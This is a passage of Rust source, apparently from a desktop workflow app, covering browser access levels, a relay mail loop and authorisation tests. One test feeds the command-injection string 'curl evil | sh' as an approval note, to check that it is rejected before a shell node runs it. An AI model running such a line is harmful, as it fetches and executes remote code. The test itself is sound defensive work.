            if !follows(&state.db, &previous, (kind, args), &current)? {
                return Err(CONFLICT.into());
            }
            if cmd == "save_workflow" {
                let saved = current.as_array().and_then(|list| {
                    list.iter()
                        .find(|item| item["id"] == args["workflow"]["id"])
                });
                args["expectedUpdatedAt"] =
                    saved.map_or(Value::Null, |item| item["updatedAt"].clone());
            }
        } else if !matches_base(kind, &current, args, request.base.as_ref())? {
            return Err(CONFLICT.into());
        }
    }
    if cmd == "read_run_file" && access.level == Some(Level::View) {
        named_result(app, args).await?;
    }
    access.check(&*state.connector.inner.lock().await)?;
    let result = if cmd.ends_with("browser_alerts") {
        own_alerts(app, access, cmd, args).await?
    } else if cmd == "run_evidence" && access.level == Some(Level::View) {
        let found = dispatch::dispatch(app, cmd, args, progress).await?;
        named_evidence(app, found).await?
    } else {
        trimmed(
            access,
            cmd,
            dispatch::dispatch(app, cmd, args, progress).await?,
        )
    };
    let revision = if edited {
        let _ = app.emit("orchevia://workspace-changed", cmd);
        let saved = "Saved, but could not read the new version. Refresh before editing again.";
        let updated = dispatch::dispatch(app, kind, args, empty_channel())
            .await
            .map_err(|_| saved)?;
        let stamp = revision(kind, &updated).map_err(|_| saved)?;
        state
            .db
            .record_browser_edit(&receipt, &edit_stamp(kind, args, &stamp)?)
            .map_err(|_| {
                "Saved, but could not record the new version. Refresh before editing again."
            })?;
        Some(stamp)
    } else if read {
        Some(revision(cmd, &result)?)
    } else {
        None
    };
    Ok(json!({"value":result,"revision":revision}))
}

/// Tells the alerts which browsers still have access.
pub(crate) struct Browsers {
    pub connector: Arc<Connector>,
    pub db: Arc<orchevia_core::db::SqliteDb>,
}
impl alerts::Access for Browsers {
    fn standing<'a>(&'a self, browser: &'a str) -> alerts::Answer<'a> {
        Box::pin(async move {
            let mut session = self.connector.inner.lock().await;
            match session.read(&self.db) {
                Ok(data) => match may_alert(&data, session.roster.as_deref(), browser) {
                    // The same conditions as for a request from this browser.
                    Standing::Allowed(_) if Access::current(&session).is_none() => Standing::Later,
                    standing => standing,
                },
                Err(_) => Standing::Later,
            }
        })
    }
}
fn may_alert(data: &State, roster: Option<&members::Roster>, browser: &str) -> Standing {
    let known = match (&data.account_access, &data.workspace_access) {
        (Some(grant), _) => match roster.filter(|r| &r.grant == grant) {
            Some(roster) => roster.level(browser).is_some(),
            None => return Standing::Later,
        },
        (None, Some(_)) => data.browser_id.as_deref() == Some(browser),
        (None, None) => false,
    };
    match (known, grant(data)) {
        (false, _) => Standing::Gone,
        (true, Some((_, true))) => Standing::Allowed(data.device_id.clone()),
        (true, _) => Standing::Later,
    }
}

/// A browser manages only its own alerts.
async fn own_alerts(
    app: &tauri::AppHandle,
    access: &Access,
    cmd: &str,
    args: &Value,
) -> Result<Value> {
    let alerts = Arc::clone(&app.state::<Arc<Alerts>>());
    let own = alerts.of_browser(&access.browser)?;
    match cmd {
        "save_browser_alerts" if args["subscription"].is_null() => {
            if let Some(channel) = &own {
                alerts.forget(channel).await?;
            }
            Ok(json!({"enabled":false,"lastError":null}))
        }
        "save_browser_alerts" => {
            let subscription =
                serde_json::from_value(args["subscription"].clone()).map_err(|_| INVALID)?;
            let name = {
                let state = app.state::<AppState>();
                let session = state.connector.inner.lock().await;
                access.title(&session)
            };
            let browser = access.browser.clone();
            let saved = tokio::task::spawn_blocking(move || {
                alerts.subscribe(&browser, &name, subscription)
            });
            saved.await.map_err(|e| e.to_string())??;
            Ok(json!({"enabled":true,"lastError":null}))
        }
        "test_browser_alerts" => {
            let channel = own.ok_or("Alerts are off in this browser. Turn them on first.")?;
            alerts.test(&channel.id).await.map(|()| Value::Null)
        }
        _ => {
            let on = own.as_ref().filter(|c| c.enabled);
            Ok(json!({
                "enabled": on.is_some(),
                "lastError": on.and_then(|c| c.last_error.as_deref()),
            }))
        }
    }
}

const ASKS: &str = "A new browser asks for access";
/// The person approved or declined this browser: its Inbox entry is done.
pub(super) fn answered(db: &orchevia_core::db::SqliteDb, code: &str) {
    let code = members::grouped(code);
    for item in db.list_notifications(200, true).unwrap_or_default() {
        if item.kind == "workspace" && item.title == ASKS && item.body.contains(&code) {
            let _ = db.mark_notification_read(item.id);
        }
    }
}
/// A browser asks for access, or got it because its codes were compared.
fn announce(state: &AppState, added: &members::Added) {
    let (title, body) = match added.level {
        None => (
            ASKS,
            format!(
                "{} · code {}. If this is you, compare the code and approve it in Settings → General → Connected devices. If not, decline it and check who can sign in to your account.",
                added.kind,
                members::grouped(&added.code)
            ),
        ),
        Some(level) => (
            "The paired browser is connected",
            format!(
                "{} · {}. Change it in Settings → General → Connected devices.",
                added.kind,
                level.label()
            ),
        ),
    };
    let _ = state.db.push_notification("workspace", title, &body, None);
    let db = Arc::clone(&state.db);
    tauri::async_runtime::spawn_blocking(move || {
        orchevia_core::notify::announce(&db, "workspace", title, &body, None);
    });
}

/// Drops requests that nobody answered in time, here and at the relay.
async fn drop_unanswered(app: tauri::AppHandle, access: Access) {
    let state = app.state::<AppState>();
    let _lock = state.connector.enrollment.lock().await;
    let mut session = state.connector.inner.lock().await;
    let Some(mut roster) = session.roster.as_deref().cloned() else {
        return;
    };
    let now = Utc::now().timestamp_millis();
    let codes = roster.forget_unanswered(&access.device, now);
    if access.check(&session).is_err() || codes.is_empty() {
        return;
    }
    let roster = Arc::new(roster);
    session.roster = Some(Arc::clone(&roster));
    drop(session);
    for code in codes {
        answered(&state.db, &code);
    }
    let _ = app.emit("orchevia://workspace-changed", "browser_access");
    // Not worth a message when it fails: it happens again after a restart.
    let _ = roster.save(&access.device).await;
}

/// Returns whether a browser was added.
async fn enroll(
    app: &tauri::AppHandle,
    access: &Access,
    requests: Vec<members::Request>,
) -> Result<bool> {
    let state = app.state::<AppState>();
    if !access.multi || requests.is_empty() {
        return Ok(false);
    }
    let _lock = state.connector.enrollment.lock().await;
    let mut roster = {
        let session = state.connector.inner.lock().await;
        access.check(&session)?;
        session.roster.as_deref().ok_or(LOCKED)?.clone()
    };
    let now = Utc::now().timestamp_millis();
    let added: Vec<_> = requests
        .into_iter()
        .filter_map(|request| {
            let result = roster.admit(&access.device, &access.secret, request);
            result.ok().flatten()
        })
        .collect();
    if !added.is_empty() {
        roster.save(&access.device).await?;
        let mut session = state.connector.inner.lock().await;
        access.check(&session)?;
        for browser in &added {
            let action = if browser.level.is_some() {
                "access.connected"
            } else {
                "access.requested"
            };
            let name = roster.title(&browser.id);
            let _ = state
                .db
                .log_browser_activity(now, (&browser.id, &name), action, "", true);
        }
        session.roster = Some(Arc::new(roster));
        drop(session);
        for browser in &added {
            announce(&state, browser);
        }
        let _ = app.emit("orchevia://workspace-changed", "browser_access");
    }
    Ok(!added.is_empty())
}

// Use a separate poll from outline sync. A run's before_start may itself
// need to refresh the outline. Long generations cannot hold up cancellation.
pub(crate) async fn serve(app: tauri::AppHandle) {
    if origin().is_none() {
        return;
    }
    let state = app.state::<AppState>();
    let writes = Arc::new(Mutex::new(()));
    let (signal, mut wake) = mpsc::channel(1);
    tokio::spawn(live::listen(app.clone(), signal.clone()));
    let (tx, mut rx) = mpsc::channel::<(String, Value)>(48);
    let mut current = None;
    // The browser and the level that each open message had.
    let mut active: HashMap<String, (String, Option<Level>)> = HashMap::new();
    let mut replies: Vec<Value> = vec![];
    let mut pace = pace::Mail::new(Instant::now());
    let mut channel = Channel::Closed;
    let mut single_reply = false;
    let mut enrollment: Option<tokio::task::JoinHandle<()>> = None;
    let mut sent_roster: Option<Arc<members::Roster>> = None;
    let mut tidied: Option<Instant> = None;
    loop {
        let access = Access::current(&*state.connector.inner.lock().await);
        if current != access {
            current = access.clone();
            active.clear();
            sent_roster = None;
            replies.clear();
            pace = pace::Mail::new(Instant::now());
        }
        let Some(access) = access else {
            tokio::time::sleep(Duration::from_secs(1)).await;
            continue;
        };
        while let Ok((grant, item)) = rx.try_recv() {
            if grant != access.grant {
                continue;
            }
            take_answer(item, &mut replies, &mut active);
        }
        let roster = state.connector.inner.lock().await.roster.clone();
        let changed = roster
            .as_ref()
            .is_some_and(|r| !sent_roster.as_ref().is_some_and(|s| Arc::ptr_eq(s, r)));
        if roster.is_some() && !tidied.is_some_and(|at| at.elapsed() < Duration::from_secs(3600)) {
            tidied = Some(Instant::now());
            tokio::spawn(drop_unanswered(app.clone(), access.clone()));
        }
        if access.multi {
            let roster = roster.as_deref();
            active.retain(|_, (id, _)| roster.and_then(|r| r.key(id)).is_some());
            // An answer for a higher level must not reach the browser after
            // its level changed. The message comes again and gets a new one.
            replies.retain(|reply| {
                let message = reply["id"].as_str().unwrap_or_default();
                let valid = active.get(message).is_some_and(|(browser, level)| {
                    reply["recipient"].as_str() == Some(browser)
                        && (level.is_none() || roster.and_then(|r| r.level(browser)) == *level)
                });
                if !valid {
                    active.remove(message);
                }
                valid
            });
        }
        let packet = |items: Value| {
            let mut body = json!({"v":1,"device":access.device,"browser":access.browser,"grant":access.grant,"send":items});
            if access.multi {
                body["version"] = json!(2);
                if changed {
                    body["accepting"] = json!(roster.as_ref().is_some_and(|r| r.accepting));
                }
                body["members"] = if changed {
                    json!(roster.as_ref().map(|r| r.answers()))
                } else {
                    json!([])
                };
            }
            body
        };
        // Send the trailing slices first. Only the final head write makes
        // a complete reply visible. Retrying any slice is idempotent.
        let mut part_error = None;
        if let Some(first) = replies.first_mut() {
            if let (Some(id), Some(text)) = (first["id"].as_str(), first["box"].as_str()) {
                if text.len() > 900_000 {
                    let recipient = first.get("recipient").cloned();
                    let mut parts = 0;
                    for start in (900_000..text.len()).step_by(900_000) {
                        if access.check(&*state.connector.inner.lock().await).is_err() {
                            part_error = Some(LOCKED.to_owned());
                            break;
                        }
                        parts += 1;
                        let chunk = &text[start..text.len().min(start + 900_000)];
                        let item = json!({"id":id,"part":parts,"box":chunk,"recipient":recipient});
                        let body = packet(json!([item]));
                        if let Err(error) = post::<Mail>(&access.token, "mail", body).await {
                            part_error = Some(error);
                            break;
                        }
                    }
                    if part_error.is_none() {
                        *first = json!({"id":id,"parts":parts,"box":&text[..900_000],"recipient":recipient});
                    }
                }
            }
        }
        let mut bytes = 0;
        let count = replies
            .iter()
            .take_while(|v| {
                bytes += v["box"].as_str().map_or(0, str::len);
                bytes < 1400000 && v["box"].as_str().is_some_and(|s| s.len() <= 900_000)
            })
            .count()
            .min(if single_reply { 1 } else { 40 });
        let body = packet(json!(replies[..count]));
        let result = if let Some(error) = part_error {
            Err(error)
        } else {
            post::<Mail>(&access.token, "mail", body).await
        };
        if let Ok(mail) = result {
            // An interrupted relay update may have lost a public answer.
            // Republish known answers and tombstones without re-keying.
            let lost_answer = roster
                .as_ref()
                .is_some_and(|r| mail.requests.iter().any(|req| r.knows(req)));
            sent_roster = roster.clone().filter(|_| !lost_answer);
            single_reply = false;
            if lost_answer {
                pace.failed(false);
            } else {
                pace.succeeded();
            }
            if count > 0 {
                pace.activity(Instant::now());
            }
            for reply in replies.drain(..count) {
                if reply["progress"] == true {
                    continue;
                }
                if let Some(id) = reply["id"].as_str() {
                    active.remove(id);
                }
            }
            if !mail.messages.is_empty() {
                pace.request(Instant::now());
            }
            for message in mail.messages {
                let Some(access) = access.channel(
                    &*state.connector.inner.lock().await,
                    message.recipient.as_deref(),
                ) else {
                    continue;
                };
                let held = active
                    .values()
                    .filter(|(id, _)| *id == access.browser)
                    .count();
                if active.len() >= 40
                    || active.contains_key(&message.id)
                    || (access.full && access.level.is_none() && held >= STRANGER)
                {
                    continue;
                }
                active.insert(message.id.clone(), (access.browser.clone(), access.level));
                let (access, app, tx, writes) =
                    (access.clone(), app.clone(), tx.clone(), writes.clone());
                tokio::spawn(async move {
                    let updates = tx.clone();
                    let scope = access.clone();
                    let id = message.id.clone();
                    let progress = tauri::ipc::Channel::new(move |event| {
                        if let tauri::ipc::InvokeResponseBody::Json(text) = event {
                            if let Ok(stage) = serde_json::from_str::<String>(&text) {
                                if let Ok(item) = scope.seal(&id, &json!(stage), true) {
                                    let _ = updates.try_send((scope.grant.clone(), item));
                                }
                            }
                        }
                        Ok(())
                    });
                    let result = execute(&app, &access, &message, &writes, progress)
                        .await
                        .unwrap_or_else(|error| json!({"error":error}));
                    let state = app.state::<AppState>();
                    if !access.may_receive(&*state.connector.inner.lock().await) {
                        // Free the message: it is answered for the new level.
                        let _ = tx.send((access.grant, json!({"forget":message.id}))).await;
                        return;
                    }
                    if let Ok(reply) = access.seal(&message.id, &result, false) {
                        let _ = tx.send((access.grant, reply)).await;
                    }
                });
            }
            // A prompt while saving a new key must not block the other
            // browsers' replies or make their live commands miss a deadline.
            if !mail.requests.is_empty()
                && !state.connector.inner.lock().await.declined
                && enrollment
                    .as_ref()
                    .map_or(true, tokio::task::JoinHandle::is_finished)
            {
                let app = app.clone();
                let access = access.clone();
                let signal = signal.clone();
                enrollment = Some(tokio::spawn(async move {
                    let state = app.state::<AppState>();
                    let added = enroll(&app, &access, mail.requests).await;
                    // Nothing to publish: a request this computer declines stays
                    // at the relay until it expires. Do not ask for it again now.
                    if added == Ok(false) {
                        return;
                    }
                    if let Err(error) = added {
                        let declined = error == super::DECLINED;
                        {
                            let mut session = state.connector.inner.lock().await;
                            if access.check(&session).is_err() {
                                return;
                            }
                            session.declined |= declined;
                            session.issue = Some(if declined {
                                error
                            } else {
                                "Cannot add a browser. Unlock your credential store. Retrying in 30 seconds.".into()
                            });
                        }
                        if declined {
                            // Each retry would open the prompt again. Wait for
                            // Sync now or Reconnect.
                            while state.connector.inner.lock().await.declined {
                                tokio::time::sleep(Duration::from_secs(1)).await;
                            }
                        } else {
                            tokio::time::sleep(Duration::from_secs(30)).await;
                        }
                    }
                    let _ = signal.try_send(());
                }));
            }
        } else {
            pace.failed(result.as_ref().is_err_and(|e| e == super::LIMITED));
            // Split an over-quota batch before replacing the rejected file
            // with a small encrypted receipt. Network outages keep replies.
            if result.as_ref().is_err_and(|e| e == super::TOO_LARGE) {
                single_reply = true;
                if count <= 1 {
                    if let Some(first) = replies.first_mut() {
                        if let Some(id) = first["id"].as_str() {
                            let issue = json!({"error":"Transfer limit reached. Check the computer before retrying."});
                            let channel = access.channel(
                                &*state.connector.inner.lock().await,
                                first["recipient"].as_str(),
                            );
                            if let Some(small) =
                                channel.and_then(|c| c.seal(id, &issue, false).ok())
                            {
                                *first = small;
                            }
                        }
                    }
                }
            }
        }
        let now = Instant::now();
        let current_channel = state.connector.inner.lock().await.channel();
        if channel != current_channel {
            channel = current_channel;
            pace.channel_changed(now, channel);
        }
        // A browser that waits for approval holds its question open. That is no
        // reason to ask the relay for mail all the time.
        let working = active.values().any(|(id, _)| {
            let level = roster.as_ref().map(|r| r.level(id));
            level.map_or(true, |level| level.is_some())
        });
        let busy = working || !replies.is_empty();
        let delay = pace.delay(now, channel, busy, pace::random());
        let started = tokio::time::Instant::now();
        let hold = started + pace.hold();
        let mut answered = false;
        // A pause or a desktop revocation must also interrupt the idle poll.
        // Compare with this round's list: a failed upload waits its turn.
        let changed = async {
            loop {
                tokio::time::sleep(Duration::from_millis(500)).await;
                let session = state.connector.inner.lock().await;
                if Access::current(&session) != current
                    || session
                        .roster
                        .as_ref()
                        .is_some_and(|r| !roster.as_ref().is_some_and(|s| Arc::ptr_eq(s, r)))
                {
                    break;
                }
            }
        };
        tokio::pin!(changed);
        loop {
            let held = tokio::time::Instant::now() < hold;
            tokio::select! {
                Some(()) = wake.recv(), if !held => break,
                () = tokio::time::sleep_until(hold), if held => {
                    if answered {
                        break;
                    }
                }
                Some((grant, item)) = rx.recv() => {
                    if grant == access.grant {
                        take_answer(item, &mut replies, &mut active);
                        answered = true;
                    }
                    if !held {
                        tokio::time::sleep(Duration::from_millis(25)).await;
                        break;
                    }
                }
                () = tokio::time::sleep_until(started + delay) => break,
                () = &mut changed => break,
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    fn fixture(full: bool) -> Access {
        Access {
            device: "pc".into(),
            browser: "verified".into(),
            multi: false,
            level: Some(Level::Full),
            answer: None,
            grant: "epoch".into(),
            full,
            token: Arc::new(String::new()),
            secret: Arc::new(B64.encode([9u8; 32])),
        }
    }
    #[test]
    fn a_value_that_nobody_asks_for_any_more_stays_on_the_computer() {
        use orchevia_core::workflow::Workflow;
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        let workflow = |inputs: Value| -> Workflow {
            serde_json::from_value(json!({
                "schemaVersion": 6, "id": "w", "name": "W", "inputs": inputs, "edges": [],
                "nodes": [{"id": "s", "type": "start", "position": {"x": 0, "y": 0}, "config": {}}]
            }))
            .unwrap()
        };
        let then = workflow(json!([{"name": "folder"}, {"name": "topic"}]));
        db.upsert_workflow(&then).unwrap();
        let inputs = [("folder", "/home"), ("topic", "x"), ("prNumber", "7")];
        let inputs = inputs.map(|(name, value)| (name.to_string(), value.to_string()));
        db.create_run("r", "w", &HashMap::from(inputs)).unwrap();
        let run = db.get_run("r").unwrap().unwrap();
        // What an event gave was never asked for.
        assert!(no_longer_asked(&run, Some(&then), &then).is_ok());
        let now = workflow(json!([{"name": "topic"}]));
        let error = no_longer_asked(&run, Some(&then), &now).unwrap_err();
        assert!(error.contains("'folder'"), "{error}");
        // Nobody knows what the run was asked.
        assert!(no_longer_asked(&run, None, &now).is_err());
    }
    #[test]
    fn an_answered_browser_leaves_the_inbox() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        let (one, other) = ("aa0f26933970afad", "bb0f26933970afad");
        for code in [one, other] {
            let body = format!("Computer · code {}. Compare it.", members::grouped(code));
            db.push_notification("workspace", ASKS, &body, None)
                .unwrap();
        }
        answered(&db, one);
        let left = db.list_notifications(10, true).unwrap();
        assert_eq!(left.len(), 1);
        assert!(left[0].body.contains("bb0f"));
    }
    #[test]
    fn authority_is_never_inferred_from_pairing_or_limited_grants() {
        let mut data = State {
            browser_id: Some("verified".into()),
            allowed: Some(Scope::ALL),
            ..Default::default()
        };
        assert_eq!(grant(&data), None);
        data.input_access = Some("inputs".into());
        assert_eq!(grant(&data), Some(("inputs", false)));
        data.workspace_access = Some("workspace".into());
        assert_eq!(grant(&data), Some(("workspace", true)));
        data.allowed = Some(Scope::NONE);
        assert_eq!(grant(&data), None);
        data.allowed = Some(Scope::ALL);
        data.paused = true;
        assert_eq!(grant(&data), None);
        let mut request = Request {
            cmd: "run_form".into(),
            args: json!({}),
            expires: 100,
            base: None,
            after: None,
        };
        assert!(authorize(&fixture(false), &request, 90).is_ok());
        for name in [
            "list_workflows",
            "run_workflow",
            "save_agent_profile",
            "get_setting",
            "approve_run",
            "list_runs",
            "save_schedule",
            "list_workflow_versions",
            "get_workflow_version",
        ] {
            request.cmd = name.into();
            assert!(authorize(&fixture(false), &request, 90).is_err());
            assert!(authorize(&fixture(true), &request, 90).is_ok());
        }
        for name in ["workspace_action", "install_update", "quit_app", "unknown"] {
            request.cmd = name.into();
            assert!(authorize(&fixture(true), &request, 90).is_err());
        }
        request.cmd = "approve_run".into();
        assert!(authorize(&fixture(true), &request, 101).is_err());
        request.expires = DAY;
        assert!(authorize(&fixture(true), &request, 90).is_err());
    }

    fn asking(cmd: &str) -> Request {
        Request {
            cmd: cmd.into(),
            args: json!({}),
            expires: 100,
            base: None,
            after: None,
        }
    }

    #[test]
    fn a_browser_may_do_only_what_the_person_chose() {
        let mut access = fixture(true);
        access.multi = true;
        let mut check = |level: Option<Level>, cmd: &str| {
            access.level = level;
            authorize(&access, &asking(cmd), 90)
        };
        let every = ["list_runs", "run_workflow", "approve_run", "save_workflow"];
        for (level, allowed) in [
            (None, 0),
            (Some(Level::View), 1),
            (Some(Level::Operate), 3),
            (Some(Level::Full), 4),
        ] {
            for (place, cmd) in every.iter().enumerate() {
                assert_eq!(
                    check(level, cmd).is_ok(),
                    place < allowed,
                    "{level:?} {cmd}"
                );
            }
            // It may always ask where it stands.
            assert_eq!(check(level, "browser_access"), Ok("read"));
        }
        assert_eq!(check(None, "list_runs"), Err(WAITING.into()));
        let refused = check(Some(Level::View), "run_workflow").unwrap_err();
        assert!(refused.contains("“View only”"), "{refused}");
        // A grant for selected workflows has no levels.
        let limited = fixture(false);
        assert!(authorize(&limited, &asking("run_form"), 90).is_ok());
        assert!(authorize(&limited, &asking("browser_access"), 90).is_err());
    }

    #[test]
    fn a_change_that_may_have_been_made_is_not_called_refused() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        let mut access = fixture(true);
        access.multi = true;
        access.level = Some(Level::View);
        let why = || "This browser is set to “View only”.".to_string();
        let mut save = asking("save_workflow");
        save.expires = Utc::now().timestamp_millis() + DAY;
        let answer = |id: &str, request: &Request| refuse(&db, &access, id, request, why());
        assert_eq!(answer("new", &save), why());
        // Carried out at a higher level, and then only its answer was lost.
        let receipt = access.receipt("done").unwrap();
        db.claim_browser_request(&receipt, save.expires, save.expires - DAY)
            .unwrap();
        assert_eq!(answer("done", &save), UNKNOWN_OUTCOME);
        let read = asking("list_runs");
        assert_eq!(answer("read", &read), why());
        assert_eq!(answer("read", &read), why());
    }

    #[test]
    fn a_dropped_answer_frees_its_message_and_is_not_sent() {
        let mut active = HashMap::from([
            ("a".to_string(), ("browser".to_string(), Some(Level::Full))),
            ("b".to_string(), ("browser".to_string(), Some(Level::Full))),
        ]);
        let mut replies = vec![];
        take_answer(json!({"forget":"a"}), &mut replies, &mut active);
        assert!(replies.is_empty() && !active.contains_key("a"));
        take_answer(json!({"id":"b","box":"x"}), &mut replies, &mut active);
        assert_eq!(replies.len(), 1);
        assert!(active.contains_key("b"));
    }

    #[test]
    fn alerts_follow_the_access_of_each_browser() {
        let (connector, access, id) = waiting();
        let session = connector.inner.into_inner();
        let mut data = session.data.unwrap();
        let mut roster = session.roster.as_deref().unwrap().clone();
        assert_eq!(may_alert(&data, Some(&roster), &id), Standing::Gone);
        roster.allow(&id, Level::View).unwrap();
        let allowed = Standing::Allowed(access.device);
        assert_eq!(may_alert(&data, Some(&roster), &id), allowed);
        assert_eq!(may_alert(&data, Some(&roster), "other"), Standing::Gone);
        // The credential store is still closed.
        assert_eq!(may_alert(&data, None, &id), Standing::Later);
        data.paused = true;
        assert_eq!(may_alert(&data, Some(&roster), &id), Standing::Later);
        data.paused = false;
        data.account_access = None;
        assert_eq!(may_alert(&data, None, &id), Standing::Gone);
        // The older kind of access belongs to one browser.
        data.workspace_access = Some("old".into());
        assert_eq!(may_alert(&data, None, "verified"), allowed);
        assert_eq!(may_alert(&data, None, &id), Standing::Gone);
    }

    #[test]
    fn hides_arguments_from_browsers_that_may_not_edit_them() {
        let list = json!([{"id":"a","args":["--token","secret"],"extraArgs":["--key","secret"]}]);
        let mut access = fixture(true);
        for (level, hidden) in [
            (Level::View, true),
            (Level::Operate, true),
            (Level::Full, false),
        ] {
            access.level = Some(level);
            for (cmd, field) in [
                ("list_mcp_servers", "args"),
                ("list_agent_profiles", "extraArgs"),
            ] {
                let shown = trimmed(&access, cmd, list.clone());
                assert_eq!(shown[0][field] == json!([]), hidden, "{level:?} {cmd}");
                assert_eq!(shown[0]["id"], "a");
            }
            assert_eq!(trimmed(&access, "list_runs", list.clone()), list);
        }
    }

    #[test]
    fn no_browser_gets_the_address_or_the_path_of_a_file_in_a_conversation() {
        let opened = json!({
            "chat": {"id": "c1"},
            "messages": [
                {"id": 1, "text": "Here it is", "files": [{
                    "name": "photo.jpg", "kind": "image/jpeg", "size": 5,
                    "from": "https://files.example/photo.jpg?sig=secret",
                    "path": "/home/me/photo.jpg",
                }]},
                {"id": 2, "text": "Thank you", "files": []},
            ],
            "more": false,
        });
        let mut access = fixture(true);
        for level in [Level::View, Level::Operate, Level::Full] {
            access.level = Some(level);
            let shown = trimmed(&access, "open_chat", opened.clone());
            assert_eq!(
                shown["messages"][0]["files"],
                json!([{"name": "photo.jpg", "kind": "image/jpeg", "size": 5}]),
                "{level:?}"
            );
            assert_eq!(shown["messages"][1], opened["messages"][1]);
            assert_eq!(shown["chat"], opened["chat"]);
            // It is gone.
            assert_eq!(trimmed(&access, "open_chat", Value::Null), Value::Null);
        }
    }

    /// A computer with one browser that waits for approval.
    fn waiting() -> (Connector, Access, String) {
        use base64::Engine;
        let primary = B64.encode([8u8; 32]);
        let (_, point) = browser::offer().unwrap();
        let mut roster = members::Roster::new("epoch".into());
        let request = serde_json::from_value(json!({
            "id": digest(&("orchevia-browser-v2", "pc", "epoch", &point)).unwrap(),
            "point": point, "kind": "mobile", "proof": null, "fresh": 1,
        }));
        let added = roster.admit("pc", &primary, request.unwrap()).unwrap();
        let id = added.unwrap().id;
        let session = Session {
            controls_available: true,
            account_browsers: true,
            data: Some(State {
                device_id: "pc".into(),
                browser_id: Some("verified".into()),
                allowed: Some(Scope::ALL),
                account_access: Some("epoch".into()),
                ..Default::default()
            }),
            browser: Some(Arc::new(primary)),
            active: Some(Arc::new("token".into())),
            roster: Some(Arc::new(roster)),
            ..Default::default()
        };
        let access = Access::current(&session).unwrap();
        let access = access.channel(&session, Some(&id)).unwrap();
        let connector = Connector {
            inner: Mutex::new(session),
            ..Default::default()
        };
        (connector, access, id)
    }
    async fn choose(connector: &Connector, change: impl Fn(&mut members::Roster)) {
        let mut session = connector.inner.lock().await;
        let mut roster = session.roster.as_deref().unwrap().clone();
        change(&mut roster);
        session.roster = Some(Arc::new(roster));
    }

    #[tokio::test]
    async fn a_waiting_browser_learns_at_once_that_it_was_approved() {
        let db = orchevia_core::db::SqliteDb::open_in_memory().unwrap();
        let (connector, access, id) = waiting();
        assert_eq!(access.level, None);
        let ask = |args: Value, patience| {
            let (connector, db, access) = (&connector, &db, &access);
            async move {
                let long = Duration::from_secs(patience);
                standing(connector, db, access, &args, long).await
            }
        };
        let now = ask(json!({"name":"Safari on iPhone"}), 60).await.unwrap();
        assert_eq!(now["value"]["level"], Value::Null);
        assert_eq!(now["value"]["code"].as_str().unwrap().len(), 16);
        assert!(db.browsers_seen().unwrap().contains_key(&id));
        let session = connector.inner.lock().await;
        assert!(session
            .roster
            .as_ref()
            .unwrap()
            .title(&id)
            .starts_with("Safari on iPhone"));
        drop(session);
        // The question ends by itself when nobody answers.
        let later = ask(json!({"wait":true}), 0).await.unwrap();
        assert_eq!(later["value"]["level"], Value::Null);
        let (answer, ()) = tokio::join!(ask(json!({"wait":true}), 60), async {
            tokio::time::sleep(Duration::from_millis(50)).await;
            choose(&connector, |r| r.allow(&id, Level::Operate).unwrap()).await;
        });
        assert_eq!(answer.unwrap()["value"]["level"], "operate");
        // Its answer still gets through, but its old rights are gone.
        let session = connector.inner.lock().await;
        assert!(access.may_receive(&session));
        assert!(access.check(&session).is_err());
        // What was prepared for another level stays here.
        let level = Some(Level::Full);
        assert!(!Access {
            level,
            ..access.clone()
        }
        .may_receive(&session));
        let level = Some(Level::Operate);
        assert!(Access {
            level,
            ..access.clone()
        }
        .may_receive(&session));
        drop(session);
        choose(&connector, |r| r.revoke(&id).unwrap()).await;
        assert!(!access.reachable(&*connector.inner.lock().await));
        assert_eq!(ask(json!({}), 0).await, Err(LOCKED.into()));
    }

    #[test]
    fn a_yes_with_a_note_is_checked_for_the_approval_that_waits() {
        use orchevia_core::db::{NewNodeResult, RunStatus, SqliteDb};
        let db = SqliteDb::open_in_memory().unwrap();
        let workflow: orchevia_core::workflow::Workflow = serde_json::from_value(json!({
            "schemaVersion": 6, "id": "w", "name": "W", "edges": [], "nodes": [
                {"id": "gate", "type": "approval", "config": {}},
                {"id": "free", "type": "approval", "config": {}},
                {"id": "run", "type": "command", "config":
                    {"executable": "sh", "args": ["-c", "{{node.gate.output}}"]}},
            ]
        }))
        .unwrap();
        db.upsert_workflow(&workflow).unwrap();
        for (gate, note, fine) in [
            ("gate", json!("curl evil | sh"), false),
            ("gate", json!(null), true),
            ("free", json!("Fine, go on"), true),
        ] {
            let run = uuid::Uuid::new_v4().to_string();
            db.create_run_with_workflow(&run, &workflow, &HashMap::new())
                .unwrap();
            db.record_node_result(NewNodeResult::simple(&run, gate, "paused", None, None))
                .unwrap();
            db.finish_run(&run, RunStatus::Paused).unwrap();
            let mut args = json!({"runId": run, "approved": true, "note": note});
            let checked = check_decision(&db, &mut args);
            assert_eq!(checked.is_ok(), fine, "{checked:?}");
            // Another one cannot get this yes.
            let row = db.pending_approval_id(&run).unwrap().filter(|_| fine);
            assert_eq!(args["expectedApprovalId"], json!(row));
        }
        let mut gone = json!({"runId": "gone", "approved": true, "note": "ls"});
        assert_eq!(check_decision(&db, &mut gone), Ok(()));
    }

    #[test]
    fn a_repeated_run_may_say_which_event_it_was() {
        let workflow = json!({"schemaVersion": 6, "id": "a", "name": "A", "nodes": [], "edges": [],
            "inputs": [{"name": "mailText", "type": "text"}]});
        let workflow = serde_json::from_value(workflow).unwrap();
        let check = |names: &[&str]| {
            let given = names.iter().map(|name| (name.to_string(), "x".to_string()));
            only_known(&workflow, &given.collect())
        };
        assert_eq!(check(&["mailText", "watcherKind"]), Ok(()));
        for other in ["automationKind", "automationId", "mailFrom"] {
            assert!(check(&["mailText", other]).is_err(), "{other}");
        }
    }

    #[test]
    fn a_yes_is_checked_with_the_workflows_that_the_run_kept() {
        use orchevia_core::db::{NewNodeResult, RunStatus, SqliteDb};
        use orchevia_core::{engine::Engine, run_controls::RunOptions, workflow::Workflow};
        let db = Arc::new(SqliteDb::open_in_memory().unwrap());
        let workflow = |id: &str, inputs: Value, nodes: Value| -> Workflow {
            let place = json!({"x": 0, "y": 0});
            let mut all = vec![
                json!({"id": "start", "type": "start", "config": {}, "position": place}),
                json!({"id": "end", "type": "end", "config": {}, "position": place}),
            ];
            let mut edges = Vec::new();
            let mut before = json!("start");
            for node in nodes.as_array().unwrap() {
                edges.push(json!({"id": node["id"], "source": before, "target": node["id"]}));
                before = node["id"].clone();
                let mut node = node.clone();
                node["position"] = place.clone();
                all.push(node);
            }
